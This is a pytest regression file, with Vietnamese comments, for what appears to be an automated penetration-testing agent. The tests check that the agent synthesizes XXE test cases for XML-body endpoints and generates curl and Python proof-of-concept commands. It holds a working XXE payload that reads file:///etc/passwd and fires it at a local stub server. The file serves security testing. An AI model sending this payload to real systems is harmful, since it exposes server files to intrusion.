# -*- coding: utf-8 -*-
"""Hồi quy lỗi chọn case XXE đợt 2 (02/12/2026).

Bug gốc: campaign xxe chỉ chạy 1 case — payload XXE gửi dạng JSON
{"data": "<xml...>"} tới POST /books/search/ (case fallback), runner
không tạo case nào cho POST /api/v1/vulnerable/xml/ (body
application/xml) dù recon gắn indicator XXE HIGH. Hai nguyên nhân:

1. File surface không có `potential_vulnerabilities` -> synthesizer
   sinh 0 case rồi rơi về FALLBACK_TEST_CASES.
2. Ngay cả khi có indicator XXE, endpoint body XML vẫn bị map thành
   request_type "json" thay vì body XML thô.
"""
import json
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import httpx

ATTACK_LAB_DIR = Path(__file__).resolve().parents[1]
if str(ATTACK_LAB_DIR) not in sys.path:
    sys.path.insert(0, str(ATTACK_LAB_DIR))

from agent.poc_generator import PoCGenerator  # noqa: E402
from agent.synthesizer import OpenAPIPayloadSynthesizer  # noqa: E402
from agent.tools import HttpDispatcher  # noqa: E402
from runner import _request_parts_for_payload, run_campaign  # noqa: E402

XML_PAYLOAD = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>'


def _bare_xml_surface() -> dict:
    """Surface đúng định dạng smoke-surface-r2.json: endpoint /xml/ trần,
    không có potential_vulnerabilities."""
    return {
        "api_title": "Smoke Round 2",
        "openapi_version": "3.0.3",
        "target_url": "http://127.0.0.1:18081",
        "endpoints": [
            {
                "description": "Parses XML payloads.",
                "method": "POST",
                "parameters": [],
                "path": "/api/v1/vulnerable/xml/",
                "request_body": {
                    "content_type": "application/xml",
                    "fields": [{"example": "<data>hi</data>", "field_type": "string", "name": "data", "required": True}],
                    "required": True,
                },
                "requires_auth": False,
                "summary": "XML data import",
                "tags": [],
            },
            {
                "description": "Search books by query.",
                "method": "GET",
                "parameters": [{"in": "query", "name": "q", "required": False, "schema": {"type": "string"}}],
                "path": "/api/v1/vulnerable/books/search/",
                "requires_auth": False,
                "summary": "Search books",
                "tags": [],
            },
        ],
    }


def test_synthesizer_derives_xxe_for_bare_xml_endpoint() -> None:
    """Endpoint trần trong file surface vẫn sinh case XXE (không rơi fallback)."""
    cases = OpenAPIPayloadSynthesizer(_bare_xml_surface()).synthesize_test_cases(campaign="xxe")
    xml_cases = [c for c in cases if c["endpoint"] == "/api/v1/vulnerable/xml/"]
    assert xml_cases, f"không có case nào cho /xml/ trong {cases}"
    case = xml_cases[0]
    assert case["family"] == "XXE"
    assert case["campaign"] == "xxe"
    assert case["method"] == "POST"
    assert case["request_type"] == "xml"
    assert case["param_name"] == "data"
    assert case["baseline_payload"] == XML_PAYLOAD
    # Không còn case fallback /books/search/ lấn át.
    assert all(c["endpoint"] != "/api/v1/vulnerable/books/search/" for c in cases)


def test_synthesizer_xml_body_with_explicit_indicator() -> None:
    """Endpoint đã có indicator XXE + body XML -> request_type xml."""
    surface = {
        "endpoints": [
            {
                "path": "/api/xml/parse/",
                "method": "POST",
                "potential_vulnerabilities": [{"vuln_type": "XXE", "target_params": ["data"]}],
                "parameters": [],
                "request_body": {
                    "content_type": "application/xml",
                    "fields": [{"name": "data", "field_type": "string"}],
                },
            }
        ]
    }
    cases = OpenAPIPayloadSynthesizer(surface).synthesize_test_cases(campaign="xxe")
    assert len(cases) == 1
    assert cases[0]["request_type"] == "xml"
    assert cases[0]["endpoint"] == "/api/xml/parse/"


def test_synthesizer_json_body_stays_json() -> None:
    """Endpoint XXE nhưng body JSON -> vẫn gửi JSON (không hồi quy)."""
    surface = {
        "endpoints": [
            {
                "path": "/api/xml/parse/",
                "method": "POST",
                "potential_vulnerabilities": [{"vuln_type": "XXE", "target_params": ["data"]}],
                "parameters": [],
                "request_body": {
                    "content_type": "application/json",
                    "fields": [{"name": "data", "field_type": "string"}],
                },
            }
        ]
    }
    cases = OpenAPIPayloadSynthesizer(surface).synthesize_test_cases(campaign="xxe")
    assert len(cases) == 1
    assert cases[0]["request_type"] == "json"


def test_request_parts_xml_raw_body() -> None:
    case = {
        "endpoint": "/api/v1/vulnerable/xml/",
        "method": "POST",
        "family": "XXE",
        "param_name": "data",
        "request_type": "xml",
        "extra_fields": {},
    }
    path, params, json_data, form_data, files, content, headers = _request_parts_for_payload(case, XML_PAYLOAD)
    assert path == "/api/v1/vulnerable/xml/"
    assert params is None and json_data is None and form_data is None and files is None
    assert content == XML_PAYLOAD
    assert headers == {"Content-Type": "application/xml"}


def test_dispatcher_sends_raw_xml_body() -> None:
    seen: dict[str, str] = {}

    def handler(request: httpx.Request) -> httpx.Response:
        seen["content_type"] = request.headers.get("content-type", "")
        seen["body"] = request.read().decode("utf-8", errors="ignore")
        return httpx.Response(200, json={"data": "root:x:0:0:root:/root:/bin/bash"})

    client = httpx.Client(transport=httpx.MockTransport(handler), timeout=5.0)
    dispatcher = HttpDispatcher(base_url="http://localhost:8000", client=client)
    result = dispatcher.dispatch(
        "POST", "/api/v1/vulnerable/xml/",
        content=XML_PAYLOAD, headers={"Content-Type": "application/xml"},
    )
    assert result.status_code == 200
    assert seen["content_type"] == "application/xml"
    assert seen["body"] == XML_PAYLOAD
    assert "root:x:0:0" in result.response_body


def test_poc_generator_xml() -> None:
    url = "http://127.0.0.1:18081/api/proxy/api/v1/vulnerable/xml/"
    curl = PoCGenerator.generate_curl_command("POST", url, XML_PAYLOAD, "data", "xml")
    assert "Content-Type: application/xml" in curl
    assert "file:///etc/passwd" in curl
    assert '"data"' not in curl  # không đóng gói JSON
    script = PoCGenerator.generate_python_script("POST", url, XML_PAYLOAD, "data", "xml")
    assert 'kwargs["content"] = PAYLOAD' in script
    assert 'HEADERS["Content-Type"] = "application/xml"' in script


class _XmlStubHandler(BaseHTTPRequestHandler):
    """Stub tối thiểu cho /xml/: ENTITY ngoài -> trả nội dung file thật."""

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length > 0 else b""
        if self.path.endswith("/api/v1/vulnerable/xml/") and b"<!ENTITY" in body:
            data = json.dumps({"data": "root:x:0:0:root:/root:/bin/bash"}).encode()
        else:
            data = json.dumps({"data": "ok"}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *args) -> None:  # giữ log sạch
        pass


def test_xxe_live_against_local_stub(tmp_path: Path) -> None:
    """End-to-end: campaign xxe với surface trần -> case /xml/ chạy thật,
    exploitation_confirmed=true (stub trả root:x:0:0)."""
    srv = ThreadingHTTPServer(("127.0.0.1", 0), _XmlStubHandler)
    port = srv.server_address[1]
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        surface = _bare_xml_surface()
        surface["target_url"] = f"http://127.0.0.1:{port}"
        surface_path = tmp_path / "surface.json"
        surface_path.write_text(json.dumps(surface), encoding="utf-8")
        report = run_campaign(
            mode="live",
            campaign="xxe",
            # Mặc định payload_variants=3 sinh thêm case biến thể;
            # test này kiểm chứng đúng 1 case XXE qua stub.
            payload_variants=1,
            target=f"http://127.0.0.1:{port}",
            surface=surface_path,
            output=tmp_path / "report.json",
            quiet=True,
        )
    finally:
        srv.shutdown()
        srv.server_close()
    assert len(report["results"]) == 1
    result = report["results"][0]
    assert result["endpoint"] == "/api/v1/vulnerable/xml/"
    assert result["method"] == "POST"
    assert result["exploitation_confirmed"] is True
    assert result["success"] is True
